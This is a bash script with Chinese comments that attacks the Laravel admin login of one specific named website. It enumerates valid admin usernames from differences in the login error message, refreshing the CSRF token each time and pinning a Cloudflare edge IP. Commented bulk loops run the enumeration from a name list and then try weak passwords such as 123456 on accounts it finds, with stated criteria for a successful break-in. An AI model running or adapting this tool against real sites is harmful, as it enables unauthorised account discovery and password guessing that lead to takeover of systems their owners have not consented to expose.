#!/usr/bin/env bash
# Laravel 后台登录「错误文案差异」用户名枚举
# 用法: ./admin_enum.sh <edge_ip|-> <username> [password]
#       第2参 = Cloudflare 边缘 IPv4（DNS 不稳时固定，如 172.67.186.224）；传 - 走正常解析
# 例:   ./admin_enum.sh 172.67.186.224 1240
set -u
EDGE="${1:--}"; U="${2:?usage: $0 <edge_ip|-> <username> [password]}"; P="${3:-wrongpass_$RANDOM}"
HOST="bodebn.cc"
BASE="https://$HOST/adminlink/auth/login"
RESOLVE=(); [ "$EDGE" != "-" ] && RESOLVE=(--resolve "$HOST:443:$EDGE")
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=$(mktemp); trap 'rm -f "$C"' EXIT

# 1) 匿名会话 + CSRF token（每次尝试都必须新取，token/session 绑定）
TOKEN=$(curl -sk "${RESOLVE[@]}" -c "$C" -A "$UA" "$BASE" \
        | grep -oP 'name="_token"\s+value="\K[^"]+' | head -1)
if [ -z "$TOKEN" ]; then echo "[-] 未取到 _token：检查路径/CF 拦截/页面是否 JS 渲染"; exit 2; fi

# 2) 用错误口令提交；只可能是 302 回登录页，不能用来判存在
CODE=$(curl -sk "${RESOLVE[@]}" -b "$C" -c "$C" -A "$UA" -o /dev/null -w '%{http_code}' \
       -d "username=$U&password=$P&remember=1&_token=$TOKEN" "$BASE")

# 3) 回读登录页，读 session flash 里的失败文案
PAGE=$(curl -sk "${RESOLVE[@]}" -b "$C" -A "$UA" "$BASE")
MSG=$(printf '%s' "$PAGE" | grep -oP '(这些凭据与我们的记录不符。|用户名或密码错误)' | head -1)

echo "[$U] http=$CODE msg=[ ${MSG:-<无匹配文案>} ]"
case "$MSG" in
  "这些凭据与我们的记录不符。") echo "  => 该后台账号【存在】（Laravel 默认凭据错误文案）";;
  "用户名或密码错误")           echo "  => 【不存在 / 非后台账号】";;
  *)                             echo "  => 无法判定：检查 token、cookie 复用、文案是否被 i18n 改写";;
esac

# ---- 批量枚举（串行、限速、每个用户名独立会话）----
# while read -r U; do ./admin_enum.sh 172.67.186.224 "$U"; sleep 1.5; done < names.txt
#
# ---- 口令强度验证（命中账号后）----
# for P in 123456 111111 000000 888888; do
#   ./admin_enum.sh 172.67.186.224 "$U" "$P"
# done
# 成功判据：POST 返回 302 且 Location 指向 /adminlink（非 /adminlink/auth/login）；
#          随后 GET /adminlink 页面出现 title「Admin | 代理工作台」。
